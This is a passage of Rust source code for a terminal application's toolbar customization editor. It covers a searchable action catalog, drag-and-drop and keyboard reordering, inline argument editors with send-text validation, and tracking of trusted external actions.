//! Interactive Toolbar Customize Mode: searchable grouped action catalog, drag-and-drop
//! onto/along/off the bar, full keyboard add/reorder/remove controls, typed inline argument
//! editors, and Esc/Cancel revert.

use crate::actions::{
    self, Action, FontChange, MAX_SEND_TEXT_BYTES, MAX_SEND_TEXT_LINES, TabDirection, TabMove,
};
use crate::ui::broadcast::Scope as BroadcastScope;
use crate::ui::icons;
use crate::ui::palette::{Palette, hsla};
use crate::ui::text_field::{FieldEvent, TextField};
use crate::ui::tiles::{Dir, FocusTarget, SplitDirection};
use crate::ui::toolbar::{ToolbarDrag, ToolbarDragSource, ToolbarEditHooks, item_display_label};
use crate::ui::widgets::{self, ButtonKind, button, checkbox, section_title, segment, segmented};
use gpui::{
    App, AppContext, Context, Div, DragMoveEvent, Entity, EventEmitter, FocusHandle, Focusable,
    InteractiveElement, IntoElement, KeyDownEvent, MouseButton, ParentElement, Render,
    ScrollHandle, SharedString, StatefulInteractiveElement, Styled, Subscription, Window, div, px,
};
use nekoterm_store::toolbar::{
    ToolbarConfig, ToolbarItem, ToolbarItemKind, ToolbarLabelMode, ToolbarPosition,
    ToolbarWidgetKind,
};
use std::collections::HashSet;
use std::rc::Rc;

#[derive(Clone, Debug)]
pub enum ToolbarEditorEvent {
    Done {
        config: ToolbarConfig,
        /// External actions newly authored or edited on this machine in this customize session.
        trusted_external: Vec<Action>,
    },
    Cancel,
}

#[derive(Clone, Copy, Debug, PartialEq, Eq, PartialOrd, Ord)]
pub enum CatalogGroup {
    App,
    Layout,
    Terminal,
    Session,
    Appearance,
    WidgetsAndBar,
}

impl CatalogGroup {
    pub const ORDER: [CatalogGroup; 6] = [
        CatalogGroup::App,
        CatalogGroup::Layout,
        CatalogGroup::Terminal,
        CatalogGroup::Session,
        CatalogGroup::Appearance,
        CatalogGroup::WidgetsAndBar,
    ];

    pub fn title(self) -> &'static str {
        match self {
            CatalogGroup::App => "App",
            CatalogGroup::Layout => "Layout",
            CatalogGroup::Terminal => "Terminal",
            CatalogGroup::Session => "Session",
            CatalogGroup::Appearance => "Appearance",
            CatalogGroup::WidgetsAndBar => "Widgets & Bar",
        }
    }
}

#[derive(Clone, Debug)]
pub struct CatalogEntry {
    pub id: String,
    pub group: CatalogGroup,
    pub title: String,
    pub keywords: &'static str,
    pub icon: &'static str,
    pub template: ToolbarItemKind,
}

impl CatalogEntry {
    /// Materialize a fresh `ToolbarItem` with a unique id for `cfg`.
    pub fn materialize(&self, cfg: &ToolbarConfig) -> ToolbarItem {
        ToolbarItem {
            id: cfg.next_item_id(),
            kind: self.template.clone(),
        }
    }

    pub fn can_nest_in_menu(&self) -> bool {
        matches!(
            self.template,
            ToolbarItemKind::Button { .. } | ToolbarItemKind::Separator
        )
    }
}

fn catalog_group_for_action(a: &Action) -> CatalogGroup {
    match a {
        Action::SplitPane { .. }
        | Action::SplitPaneLocal { .. }
        | Action::ClosePane
        | Action::DetachPane
        | Action::FocusPane { .. }
        | Action::ResizePane { .. }
        | Action::ToggleZoom
        | Action::ToggleFloatPane
        | Action::Arrange { .. }
        | Action::SnapPane { .. }
        | Action::NewTab
        | Action::NewTabWithShell
        | Action::NewWindow
        | Action::MoveTabToNewWindow
        | Action::CloseTab
        | Action::CycleTab { .. }
        | Action::MoveTab { .. }
        | Action::SwitchToTab { .. }
        | Action::NextTmuxWindow
        | Action::PreviousTmuxWindow
        | Action::RenameTab
        | Action::SaveLayout
        | Action::OpenLayout { .. } => CatalogGroup::Layout,
        Action::FindInTerminal
        | Action::CopyLastOutput
        | Action::PreviousPrompt
        | Action::NextPrompt
        | Action::ShowShellIntegration
        | Action::ToggleLogging
        | Action::OpenLogFolder
        | Action::ToggleAsciinemaRecord
        | Action::ExportAsciinema
        | Action::ManageTriggers
        | Action::ToggleBroadcast { .. }
        | Action::StopBroadcast
        | Action::ToggleFleetDiff
        | Action::OpenTmuxSession
        | Action::ToggleObserveMode
        | Action::ToggleQuickCommands
        | Action::RunQuickCommand { .. }
        | Action::SendText { .. } => CatalogGroup::Terminal,
        Action::QuickConnect
        | Action::OpenBookmark { .. }
        | Action::Reconnect
        | Action::ReconnectFresh
        | Action::OpenFiles
        | Action::ToggleTransfers
        | Action::FilesArrangement
        | Action::FilesFollowTerminal
        | Action::FilesGoTerminalFolder
        | Action::PortForwards
        | Action::InbandSendFile
        | Action::InbandReceiveFile
        | Action::Containers
        | Action::DiscoverHosts
        | Action::SerialToggleDtr
        | Action::SerialToggleRts
        | Action::SerialSendBreak
        | Action::SerialBaudUp
        | Action::SerialBaudDown
        | Action::TelnetDetails
        | Action::DismissNotices
        | Action::NoticeHistory => CatalogGroup::Session,
        Action::ChangeFontSize { .. }
        | Action::Themes
        | Action::ToggleSidebar
        | Action::ToggleToolbar
        | Action::ToggleAiAssistant
        | Action::ToggleWidgets => CatalogGroup::Appearance,
        Action::FocusSidebar
        | Action::FocusSearch
        | Action::FocusPanel { .. }
        | Action::CyclePanelTab { .. }
        | Action::NewBookmark
        | Action::NewGroup
        | Action::Settings
        | Action::CommandPalette
        | Action::ImportExport
        | Action::ImportSshConfig
        | Action::SyncNow
        | Action::Secrets
        | Action::ManageKnownHosts
        | Action::LockVault
        | Action::CancelKeychainWait
        | Action::GenerateSshKey
        | Action::ManageMcpServers
        | Action::CheckForUpdates
        | Action::OpenProfiles
        | Action::ReportProblem
        | Action::ShowShortcuts
        | Action::ShowAbout
        | Action::CustomizeToolbar
        | Action::Quit => CatalogGroup::App,
    }
}

/// Build the full grouped catalog of actions, custom items, live widgets, and layout items.
pub fn build_catalog(
    default_bookmark: Option<&str>,
    default_quick_command: Option<&str>,
) -> Vec<CatalogEntry> {
    let mut entries = Vec::new();
    for a in actions::listed() {
        if matches!(a, Action::CustomizeToolbar) {
            continue;
        }
        let text = a.text();
        entries.push(CatalogEntry {
            id: format!("act-{text}"),
            group: catalog_group_for_action(&a),
            title: a.title(),
            keywords: "",
            icon: icons::default_icon_for_action(&a),
            template: ToolbarItemKind::Button {
                action: text,
                icon: None,
                label: None,
                tooltip: None,
            },
        });
    }

    // Parameterized actions with typed UI pickers.
    entries.push(CatalogEntry {
        id: "special-send-text".into(),
        group: CatalogGroup::Terminal,
        title: "Send text...".into(),
        keywords: "snippet command type paste script",
        icon: "send_text",
        template: ToolbarItemKind::Button {
            action: Action::SendText {
                text: "echo hello".into(),
                enter: true,
            }
            .text(),
            icon: Some("send_text".into()),
            label: Some("Send text".into()),
            tooltip: None,
        },
    });
    entries.push(CatalogEntry {
        id: "special-open-bookmark".into(),
        group: CatalogGroup::Session,
        title: "Open bookmark...".into(),
        keywords: "connect host ssh serial telnet",
        icon: "bookmark",
        template: ToolbarItemKind::Button {
            action: Action::OpenBookmark {
                id: default_bookmark.unwrap_or("pick-bookmark").into(),
            }
            .text(),
            icon: Some("bookmark".into()),
            label: Some("Bookmark".into()),
            tooltip: None,
        },
    });
    entries.push(CatalogEntry {
        id: "special-quick-cmd".into(),
        group: CatalogGroup::Terminal,
        title: "Run quick command...".into(),
        keywords: "snippet macro command",
        icon: "send_text",
        template: ToolbarItemKind::Button {
            action: Action::RunQuickCommand {
                id: default_quick_command.unwrap_or("pick-command").into(),
            }
            .text(),
            icon: Some("send_text".into()),
            label: Some("Quick cmd".into()),
            tooltip: None,
        },
    });
    entries.push(CatalogEntry {
        id: "special-resize-pane".into(),
        group: CatalogGroup::Layout,
        title: "Resize active pane...".into(),
        keywords: "split size grow shrink",
        icon: "split_right",
        template: ToolbarItemKind::Button {
            action: Action::ResizePane {
                direction: Dir::Right,
                step: 5,
            }
            .text(),
            icon: Some("split_right".into()),
            label: Some("Resize pane".into()),
            tooltip: None,
        },
    });

    // Bar structure & live widgets.
    entries.push(CatalogEntry {
        id: "special-menu".into(),
        group: CatalogGroup::WidgetsAndBar,
        title: "Dropdown menu".into(),
        keywords: "folder group submenu popup",
        icon: "more",
        template: ToolbarItemKind::Menu {
            icon: Some("more".into()),
            label: "Menu".into(),
            items: Vec::new(),
        },
    });
    entries.push(CatalogEntry {
        id: "widget-broadcast".into(),
        group: CatalogGroup::WidgetsAndBar,
        title: "Broadcast indicator widget".into(),
        keywords: "live status broadcast panes",
        icon: "broadcast",
        template: ToolbarItemKind::Widget(ToolbarWidgetKind::BroadcastIndicator),
    });
    entries.push(CatalogEntry {
        id: "widget-session".into(),
        group: CatalogGroup::WidgetsAndBar,
        title: "Session status widget".into(),
        keywords: "live status connection protocol",
        icon: "terminal",
        template: ToolbarItemKind::Widget(ToolbarWidgetKind::SessionStatus),
    });
    entries.push(CatalogEntry {
        id: "widget-logging".into(),
        group: CatalogGroup::WidgetsAndBar,
        title: "Logging toggle widget".into(),
        keywords: "live record rec log",
        icon: "record",
        template: ToolbarItemKind::Widget(ToolbarWidgetKind::LoggingToggle),
    });
    entries.push(CatalogEntry {
        id: "layout-separator".into(),
        group: CatalogGroup::WidgetsAndBar,
        title: "Separator".into(),
        keywords: "divider line",
        icon: "more",
        template: ToolbarItemKind::Separator,
    });
    entries.push(CatalogEntry {
        id: "layout-spacer".into(),
        group: CatalogGroup::WidgetsAndBar,
        title: "Flexible spacer".into(),
        keywords: "gap align right spring",
        icon: "more",
        template: ToolbarItemKind::Spacer,
    });

    entries
}

/// Filter `entries` by whitespace-separated query words across title, group title, and keywords.
pub fn filter_catalog<'a>(entries: &'a [CatalogEntry], query: &str) -> Vec<&'a CatalogEntry> {
    let words: Vec<String> = query.split_whitespace().map(str::to_lowercase).collect();
    if words.is_empty() {
        return entries.iter().collect();
    }
    entries
        .iter()
        .filter(|e| {
            let hay = format!("{} {} {}", e.title, e.group.title(), e.keywords).to_lowercase();
            words.iter().all(|w| hay.contains(w.as_str()))
        })
        .collect()
}

pub struct ToolbarEditor {
    focus: FocusHandle,
    palette: Palette,
    original: ToolbarConfig,
    working: ToolbarConfig,
    selected_id: Option<String>,
    /// Item IDs newly added during this customize session (only these may auto-trust `SendText`).
    created_items: HashSet<String>,
    /// Tracks item ids newly created or whose non-`SendText` external action was edited on this machine.
    authored_items: HashSet<String>,
    drag_hover: Option<usize>,
    catalog: Vec<CatalogEntry>,
    bookmarks: Vec<(String, String)>,
    quick_commands: Vec<(String, String)>,
    search_field: Entity<TextField>,
    label_field: Entity<TextField>,
    tooltip_field: Entity<TextField>,
    send_text_field: Entity<TextField>,
    syncing_fields: bool,
    validation_error: Option<String>,
    catalog_scroll: ScrollHandle,
    inspector_scroll: ScrollHandle,
    _subs: Vec<Subscription>,
}

impl EventEmitter<ToolbarEditorEvent> for ToolbarEditor {}

impl Focusable for ToolbarEditor {
    fn focus_handle(&self, _cx: &App) -> FocusHandle {
        self.focus.clone()
    }
}

impl ToolbarEditor {
    pub fn new(
        current: ToolbarConfig,
        bookmarks: Vec<(String, String)>,
        quick_commands: Vec<(String, String)>,
        palette: Palette,
        cx: &mut Context<Self>,
    ) -> Self {
        let mut working = current.clone();
        // Entering customize mode reveals the toolbar if it was hidden; Cancel/Esc reverts to `original`.
        if working.position == ToolbarPosition::Hidden {
            working.position = ToolbarPosition::Top;
        }
        let first_sel = working.items.first().map(|i| i.id.clone());
        let catalog = build_catalog(
            bookmarks.first().map(|(id, _)| id.as_str()),
            quick_commands.first().map(|(id, _)| id.as_str()),
        );

        let search_field = cx.new(|cx| {
            TextField::new("tb-ed-search", cx).placeholder("Search actions, widgets, or spacers...")
        });
        let label_field =
            cx.new(|cx| TextField::new("tb-ed-label", cx).placeholder("Default action label"));
        let tooltip_field = cx.new(|cx| {
            TextField::new("tb-ed-tooltip", cx).placeholder("Default tooltip + shortcut")
        });
        let send_text_field = cx.new(|cx| {
            TextField::new("tb-ed-send-text", cx)
                .multiline(4)
                .placeholder("Command or text to send...")
        });

        let mut subs = Vec::new();
        subs.push(
            cx.subscribe(&search_field, |this, f, ev: &FieldEvent, cx| match ev {
                FieldEvent::Changed => cx.notify(),
                FieldEvent::Cancel => {
                    if !f.read(cx).text().is_empty() {
                        f.update(cx, |tf, cx| tf.set_text("", cx));
                        cx.notify();
                    } else {
                        this.emit_cancel(cx);
                    }
                }
                FieldEvent::Submit => {}
            }),
        );
        subs.push(
            cx.subscribe(&label_field, |this, f, ev: &FieldEvent, cx| match ev {
                FieldEvent::Changed if !this.syncing_fields => {
                    let text = f.read(cx).text().to_string();
                    this.apply_selected_label(text);
                    cx.notify();
                }
                FieldEvent::Cancel => this.emit_cancel(cx),
                _ => {}
            }),
        );
        subs.push(
            cx.subscribe(&tooltip_field, |this, f, ev: &FieldEvent, cx| match ev {
                FieldEvent::Changed if !this.syncing_fields => {
                    let text = f.read(cx).text().to_string();
                    this.apply_selected_tooltip(text);
                    cx.notify();
                }
                FieldEvent::Cancel => this.emit_cancel(cx),
                _ => {}
            }),
        );
        subs.push(
            cx.subscribe(&send_text_field, |this, f, ev: &FieldEvent, cx| match ev {
                FieldEvent::Changed if !this.syncing_fields => {
                    let text = f.read(cx).text().to_string();
                    this.apply_selected_send_text(text);
                    cx.notify();
                }
                FieldEvent::Cancel => this.emit_cancel(cx),
                _ => {}
            }),
        );

        let mut ed = Self {
            focus: cx.focus_handle(),
            palette,
            original: current,
            working,
            selected_id: None,
            created_items: HashSet::new(),
            authored_items: HashSet::new(),
            drag_hover: None,
            catalog,
            bookmarks,
            quick_commands,
            search_field,
            label_field,
            tooltip_field,
            send_text_field,
            syncing_fields: false,
            validation_error: None,
            catalog_scroll: ScrollHandle::new(),
            inspector_scroll: ScrollHandle::new(),
            _subs: subs,
        };
        ed.select_item(first_sel, cx);
        ed
    }

    pub fn config(&self) -> &ToolbarConfig {
        &self.working
    }

    pub fn original(&self) -> &ToolbarConfig {
        &self.original
    }

    pub fn refresh_targets(
        &mut self,
        bookmarks: Vec<(String, String)>,
        quick_commands: Vec<(String, String)>,
        cx: &mut Context<Self>,
    ) {
        if self.bookmarks == bookmarks && self.quick_commands == quick_commands {
            return;
        }
        self.bookmarks = bookmarks;
        self.quick_commands = quick_commands;
        self.catalog = build_catalog(
            self.bookmarks.first().map(|(id, _)| id.as_str()),
            self.quick_commands.first().map(|(id, _)| id.as_str()),
        );
        cx.notify();
    }

    pub fn set_palette(&mut self, p: Palette, cx: &mut Context<Self>) {
        self.palette = p;
        for f in [
            &self.search_field,
            &self.label_field,
            &self.tooltip_field,
            &self.send_text_field,
        ] {
            f.update(cx, |tf, _| tf.set_palette(p));
        }
    }

    pub fn set_drag_hover(&mut self, slot: Option<usize>, cx: &mut Context<Self>) {
        if self.drag_hover != slot {
            self.drag_hover = slot;
            cx.notify();
        }
    }

    pub fn select_item(&mut self, id: Option<String>, cx: &mut Context<Self>) {
        self.selected_id = id;
        self.validation_error = None;
        self.sync_fields_from_selection(cx);
        cx.notify();
    }

    /// Parent menu id if a menu (or one of its children) is currently selected.
    pub fn active_menu_id(&self) -> Option<String> {
        let sel = self.selected_id.as_deref()?;
        for item in &self.working.items {
            if let ToolbarItemKind::Menu { items, .. } = &item.kind
                && (item.id == sel || items.iter().any(|c| c.id == sel))
            {
                return Some(item.id.clone());
            }
        }
        None
    }

    pub fn add_from_catalog(
        &mut self,
        entry_id: &str,
        at: Option<usize>,
        into_menu: Option<&str>,
        cx: &mut Context<Self>,
    ) {
        let Some(entry) = self.catalog.iter().find(|e| e.id == entry_id).cloned() else {
            return;
        };
        let item = entry.materialize(&self.working);
        let new_id = item.id.clone();
        let added = if let Some(menu_id) = into_menu {
            self.working.add_menu_item(menu_id, item, at)
        } else {
            self.working.add_item(item, at)
        };
        if added {
            self.created_items.insert(new_id.clone());
            self.authored_items.insert(new_id.clone());
            self.select_item(Some(new_id), cx);
        }
    }

    pub fn drop_at_slot(
        &mut self,
        drag: ToolbarDrag,
        fallback_slot: usize,
        cx: &mut Context<Self>,
    ) {
        let slot = self.drag_hover.unwrap_or(fallback_slot);
        self.drag_hover = None;
        match drag.source {
            ToolbarDragSource::Catalog(mut proto) => {
                proto.id = self.working.next_item_id();
                let new_id = proto.id.clone();
                if self.working.add_item(proto, Some(slot)) {
                    self.created_items.insert(new_id.clone());
                    self.authored_items.insert(new_id.clone());
                    self.select_item(Some(new_id), cx);
                }
            }
            ToolbarDragSource::BarItem(id) => {
                if self.working.move_item_to_slot(&id, slot) {
                    self.select_item(Some(id), cx);
                }
            }
        }
        cx.notify();
    }

    pub fn handle_drop_off_bar(&mut self, drag: ToolbarDrag, cx: &mut Context<Self>) {
        self.drag_hover = None;
        if let ToolbarDragSource::BarItem(id) = drag.source {
            self.remove_item(&id, cx);
        } else {
            cx.notify();
        }
    }

    pub fn remove_item(&mut self, id: &str, cx: &mut Context<Self>) {
        if self.working.remove_item(id) {
            self.created_items
                .retain(|k| self.working.find_item(k).is_some());
            self.authored_items
                .retain(|k| self.working.find_item(k).is_some());
            let sel_gone = self
                .selected_id
                .as_deref()
                .is_some_and(|sel| self.working.find_item(sel).is_none());
            if sel_gone {
                let next = self.working.items.first().map(|i| i.id.clone());
                self.select_item(next, cx);
            } else {
                cx.notify();
            }
        }
    }

    pub fn step_selected(&mut self, forward: bool, cx: &mut Context<Self>) {
        if let Some(id) = self.selected_id.clone()
            && self.working.step_item(&id, forward)
        {
            cx.notify();
        }
    }

    pub fn reset_to_default(&mut self, cx: &mut Context<Self>) {
        // Reset restores default items + label mode while staying visible during edit mode.
        self.working = ToolbarConfig {
            position: ToolbarPosition::Top,
            ..Default::default()
        };
        self.created_items.clear();
        self.authored_items.clear();
        let first = self.working.items.first().map(|i| i.id.clone());
        self.select_item(first, cx);
    }

    pub fn emit_done(&mut self, cx: &mut Context<Self>) {
        if let Some(id) = self.selected_id.as_deref()
            && let Some(item) = self.working.find_item(id)
            && let ToolbarItemKind::Button { action, .. } = &item.kind
            && matches!(actions::parse(action), Ok(Action::SendText { .. }))
        {
            let latest = self.send_text_field.read(cx).text().to_string();
            let normalized = actions::normalize_send_text(&latest);
            if let Err(e) =
                actions::check_send_text(&normalized, MAX_SEND_TEXT_BYTES, MAX_SEND_TEXT_LINES)
            {
                self.validation_error = Some(format!("Send text: {e}"));
                cx.notify();
                return;
            }
        }
        if self.validation_error.is_some() {
            cx.notify();
            return;
        }
        if let Err(why) = nekoterm_store::toolbar::validate_config(&self.working) {
            self.validation_error = Some(why);
            cx.notify();
            return;
        }
        let mut trusted_external = Vec::new();
        let mut consider = |item: &ToolbarItem| {
            let ToolbarItemKind::Button { action, .. } = &item.kind else {
                return;
            };
            let Ok(act) = actions::parse(action) else {
                return;
            };
            if !act.is_external() {
                return;
            }
            let trusted = match &act {
                Action::SendText { .. } => self.created_items.contains(&item.id),
                _ => {
                    self.created_items.contains(&item.id) || self.authored_items.contains(&item.id)
                }
            };
            if trusted {
                trusted_external.push(act);
            }
        };
        for item in &self.working.items {
            consider(item);
            if let ToolbarItemKind::Menu { items, .. } = &item.kind {
                for child in items {
                    consider(child);
                }
            }
        }
        cx.emit(ToolbarEditorEvent::Done {
            config: self.working.clone(),
            trusted_external,
        });
    }

    pub fn emit_cancel(&mut self, cx: &mut Context<Self>) {
        self.working = self.original.clone();
        cx.emit(ToolbarEditorEvent::Cancel);
    }

    pub fn edit_hooks(&self, this: Entity<Self>, cx: &App) -> ToolbarEditHooks {
        let this_sel = this.clone();
        let this_rm = this.clone();
        let this_hov = this.clone();
        let this_drop = this;
        ToolbarEditHooks {
            selected_id: self.selected_id.clone(),
            drag_slot: self.drag_hover.filter(|_| cx.has_active_drag()),
            on_select: Rc::new(move |id, _w, cx| {
                this_sel.update(cx, |ed, cx| ed.select_item(Some(id), cx));
            }),
            on_remove: Rc::new(move |id, _w, cx| {
                this_rm.update(cx, |ed, cx| ed.remove_item(&id, cx));
            }),
            on_drag_hover: Rc::new(move |slot, _w, cx| {
                this_hov.update(cx, |ed, cx| ed.set_drag_hover(slot, cx));
            }),
            on_drop_slot: Rc::new(move |drag, slot, _w, cx| {
                this_drop.update(cx, |ed, cx| ed.drop_at_slot(drag, slot, cx));
            }),
        }
    }

    fn sync_fields_from_selection(&mut self, cx: &mut Context<Self>) {
        self.syncing_fields = true;
        let sel = self
            .selected_id
            .as_deref()
            .and_then(|id| self.working.find_item(id))
            .cloned();
        match sel.as_ref().map(|i| &i.kind) {
            Some(ToolbarItemKind::Button {
                action,
                label,
                tooltip,
                ..
            }) => {
                self.label_field
                    .update(cx, |f, cx| f.set_text(label.as_deref().unwrap_or(""), cx));
                self.tooltip_field
                    .update(cx, |f, cx| f.set_text(tooltip.as_deref().unwrap_or(""), cx));
                if let Ok(Action::SendText { text, .. }) = actions::parse(action) {
                    self.send_text_field
                        .update(cx, |f, cx| f.set_text(&text, cx));
                } else {
                    self.send_text_field.update(cx, |f, cx| f.set_text("", cx));
                }
            }
            Some(ToolbarItemKind::Menu { label, .. }) => {
                self.label_field.update(cx, |f, cx| f.set_text(label, cx));
                self.tooltip_field.update(cx, |f, cx| f.set_text("", cx));
                self.send_text_field.update(cx, |f, cx| f.set_text("", cx));
            }
            _ => {
                self.label_field.update(cx, |f, cx| f.set_text("", cx));
                self.tooltip_field.update(cx, |f, cx| f.set_text("", cx));
                self.send_text_field.update(cx, |f, cx| f.set_text("", cx));
            }
        }
        self.syncing_fields = false;
    }

    fn apply_selected_label(&mut self, text: String) {
        let Some(id) = self.selected_id.clone() else {
            return;
        };
        let Some(item) = self.working.find_item_mut(&id) else {
            return;
        };
        let trimmed = text.trim().to_string();
        match &mut item.kind {
            ToolbarItemKind::Button { label, .. } => {
                *label = if trimmed.is_empty() {
                    None
                } else {
                    Some(trimmed)
                };
            }
            ToolbarItemKind::Menu { label, .. } => {
                *label = if trimmed.is_empty() {
                    "Menu".into()
                } else {
                    trimmed
                };
            }
            _ => {}
        }
    }

    fn apply_selected_tooltip(&mut self, text: String) {
        let Some(id) = self.selected_id.clone() else {
            return;
        };
        if let Some(item) = self.working.find_item_mut(&id)
            && let ToolbarItemKind::Button { tooltip, .. } = &mut item.kind
        {
            let trimmed = text.trim().to_string();
            *tooltip = if trimmed.is_empty() {
                None
            } else {
                Some(trimmed)
            };
        }
    }

    fn apply_selected_icon(&mut self, icon_id: Option<&str>, cx: &mut Context<Self>) {
        let Some(id) = self.selected_id.clone() else {
            return;
        };
        if let Some(item) = self.working.find_item_mut(&id) {
            match &mut item.kind {
                ToolbarItemKind::Button { icon, .. } | ToolbarItemKind::Menu { icon, .. } => {
                    *icon = icon_id.map(str::to_string);
                }
                _ => {}
            }
        }
        cx.notify();
    }

    fn apply_selected_action(&mut self, new_action: Action, cx: &mut Context<Self>) {
        if let Err(e) = new_action.validate() {
            self.validation_error = Some(e.to_string());
            cx.notify();
            return;
        }
        let Some(id) = self.selected_id.clone() else {
            return;
        };
        if let Some(item) = self.working.find_item_mut(&id)
            && let ToolbarItemKind::Button { action, .. } = &mut item.kind
        {
            *action = new_action.text();
            self.validation_error = None;
            if new_action.is_external() && !matches!(new_action, Action::SendText { .. }) {
                self.authored_items.insert(id);
            }
        }
        cx.notify();
    }

    fn apply_selected_send_text(&mut self, raw: String) {
        let Some(id) = self.selected_id.clone() else {
            return;
        };
        let normalized = actions::normalize_send_text(&raw);
        if let Err(e) =
            actions::check_send_text(&normalized, MAX_SEND_TEXT_BYTES, MAX_SEND_TEXT_LINES)
        {
            self.validation_error = Some(format!("Send text: {e}"));
            return;
        }
        let Some(item) = self.working.find_item_mut(&id) else {
            return;
        };
        if let ToolbarItemKind::Button { action, .. } = &mut item.kind {
            let enter = match actions::parse(action) {
                Ok(Action::SendText { enter, .. }) => enter,
                _ => true,
            };
            let act = Action::SendText {
                text: normalized,
                enter,
            };
            *action = act.text();
            self.validation_error = None;
        }
    }

    fn render_catalog(&self, cx: &Context<Self>) -> Div {
        let p = self.palette;
        let query = self.search_field.read(cx).text().to_string();
        let filtered = filter_catalog(&self.catalog, &query);
        let active_menu = self.active_menu_id();

        let mut list = div()
            .id("tb-catalog-list")
            .flex_1()
            .min_h(px(0.0))
            .overflow_y_scroll()
            .track_scroll(&self.catalog_scroll)
            .pr_2()
            .flex()
            .flex_col()
            .gap_1();

        for group in CatalogGroup::ORDER {
            let group_items: Vec<&&CatalogEntry> =
                filtered.iter().filter(|e| e.group == group).collect();
            if group_items.is_empty() {
                continue;
            }
            list = list.child(div().pt_2().pb_1().child(section_title(group.title(), &p)));
            for entry in group_items {
                let entry_id = entry.id.clone();
                let entry_id_menu = entry.id.clone();
                let segs = icons::icon_by_id(entry.icon).unwrap_or(icons::TERMINAL);
                let drag = ToolbarDrag {
                    source: ToolbarDragSource::Catalog(entry.materialize(&self.working)),
                    label: entry.title.clone(),
                };
                let pal = p;
                let can_nest = entry.can_nest_in_menu();

                let mut row = div()
                    .id(SharedString::from(format!("tb-cat-{}", entry.id)))
                    .px_2()
                    .py_1()
                    .rounded_sm()
                    .border_1()
                    .border_color(hsla(p.border))
                    .bg(hsla(p.panel))
                    .flex()
                    .flex_row()
                    .items_center()
                    .gap_2()
                    .hover(|s| s.bg(hsla(p.hover)))
                    .cursor_grab()
                    .on_drag(drag, {
                        let this = cx.entity();
                        move |d, _at, _w, cx| {
                            this.update(cx, |ed, cx| ed.set_drag_hover(None, cx));
                            crate::ui::toolbar::make_drag_ghost(d.label.clone(), pal, cx)
                        }
                    })
                    .child(icons::icon(segs, hsla(p.text_dim)))
                    .child(
                        div()
                            .flex_1()
                            .min_w_0()
                            .truncate()
                            .text_size(px(12.0))
                            .text_color(hsla(p.text))
                            .child(entry.title.clone()),
                    );

                if let Some(menu_id) = active_menu.clone()
                    && can_nest
                {
                    let m_id = menu_id;
                    let e_id = entry_id_menu;
                    row = row.child(button(
                        SharedString::from(format!("tb-cat-menu-{}", entry.id)),
                        "+ Menu",
                        ButtonKind::Secondary,
                        true,
                        &p,
                        cx.listener(move |this, _, _, cx| {
                            this.add_from_catalog(&e_id, None, Some(&m_id), cx);
                        }),
                    ));
                }

                row = row.child(button(
                    SharedString::from(format!("tb-cat-add-{}", entry.id)),
                    "Add",
                    ButtonKind::Secondary,
                    self.working.items.len() < nekoterm_store::toolbar::MAX_ITEMS,
                    &p,
                    cx.listener(move |this, _, _, cx| {
                        this.add_from_catalog(&entry_id, None, None, cx);
                    }),
                ));

                list = list.child(row);
            }
        }

        if filtered.is_empty() {
            list = list.child(
                div()
                    .py_6()
                    .text_size(px(12.0))
                    .text_color(hsla(p.text_dim))
                    .child("No matching actions or widgets."),
            );
        }

        div()
            .flex_1()
            .min_w_0()
            .min_h(px(0.0))
            .flex()
            .flex_col()
            .gap_2()
            .child(section_title("Catalog (drag to bar or click Add)", &p))
            .child(self.search_field.clone())
            .child(list)
    }

    fn render_inspector(&self, cx: &Context<Self>) -> Div {
        let p = self.palette;
        let Some(sel_id) = self.selected_id.clone() else {
            return div()
                .w(px(330.0))
                .flex_none()
                .p_3()
                .bg(hsla(p.panel))
                .border_1()
                .border_color(hsla(p.border))
                .rounded_sm()
                .text_size(px(12.0))
                .text_color(hsla(p.text_dim))
                .child("Select any item on the toolbar above to edit its icon, label, order, or arguments.");
        };

        let Some(item) = self.working.find_item(&sel_id).cloned() else {
            return div();
        };

        let is_child = !self.working.items.iter().any(|i| i.id == sel_id);
        let title = item_display_label(&item);
        let id_rm = sel_id.clone();

        let reorder_row = div()
            .flex()
            .flex_row()
            .flex_wrap()
            .gap_1p5()
            .child(button(
                "tb-ed-prev",
                if is_child { "Move up" } else { "Move left" },
                ButtonKind::Secondary,
                true,
                &p,
                cx.listener(|this, _, _, cx| this.step_selected(false, cx)),
            ))
            .child(button(
                "tb-ed-next",
                if is_child { "Move down" } else { "Move right" },
                ButtonKind::Secondary,
                true,
                &p,
                cx.listener(|this, _, _, cx| this.step_selected(true, cx)),
            ))
            .child(button(
                "tb-ed-remove",
                "Remove",
                ButtonKind::Danger,
                true,
                &p,
                cx.listener(move |this, _, _, cx| this.remove_item(&id_rm, cx)),
            ));

        let mut body = div()
            .id("tb-ed-inspector-scroll")
            .flex_1()
            .min_h(px(0.0))
            .overflow_y_scroll()
            .track_scroll(&self.inspector_scroll)
            .flex()
            .flex_col()
            .gap_3();

        match &item.kind {
            ToolbarItemKind::Button { action, icon, .. } => {
                body = body
                    .child(self.field_block("Label", self.label_field.clone()))
                    .child(self.field_block("Tooltip", self.tooltip_field.clone()))
                    .child(self.render_icon_picker(icon.as_deref(), cx));

                match actions::parse(action) {
                    Ok(act) => {
                        body = body.child(self.render_action_args(&act, cx));
                    }
                    Err(_) => {
                        body = body.child(
                            div()
                                .p_2()
                                .rounded_sm()
                                .border_1()
                                .border_color(hsla(p.border))
                                .bg(hsla(p.input_bg))
                                .text_size(px(12.0))
                                .text_color(hsla(p.text_dim))
                                .child(
                                    "Unavailable action from a newer version (preserved on save).",
                                ),
                        );
                    }
                }
            }
            ToolbarItemKind::Menu { icon, items, .. } => {
                let menu_id = sel_id.clone();
                body = body
                    .child(self.field_block("Menu label", self.label_field.clone()))
                    .child(self.render_icon_picker(icon.as_deref(), cx))
                    .child(self.render_menu_children(&menu_id, items, cx));
            }
            ToolbarItemKind::Widget(kind) => {
                let desc = match kind {
                    ToolbarWidgetKind::BroadcastIndicator => {
                        "Shows active broadcast typing scope and pane count. Click in the toolbar to toggle or stop."
                    }
                    ToolbarWidgetKind::SessionStatus => {
                        "Shows the active pane's session type and connection state."
                    }
                    ToolbarWidgetKind::LoggingToggle => {
                        "Shows live recording indicator (REC) and toggles session logging."
                    }
                };
                body = body.child(
                    div()
                        .text_size(px(12.0))
                        .text_color(hsla(p.text_dim))
                        .child(desc),
                );
            }
            ToolbarItemKind::Separator => {
                body = body.child(
                    div()
                        .text_size(px(12.0))
                        .text_color(hsla(p.text_dim))
                        .child("Visual vertical divider between toolbar items."),
                );
            }
            ToolbarItemKind::Spacer => {
                body = body.child(
                    div()
                        .text_size(px(12.0))
                        .text_color(hsla(p.text_dim))
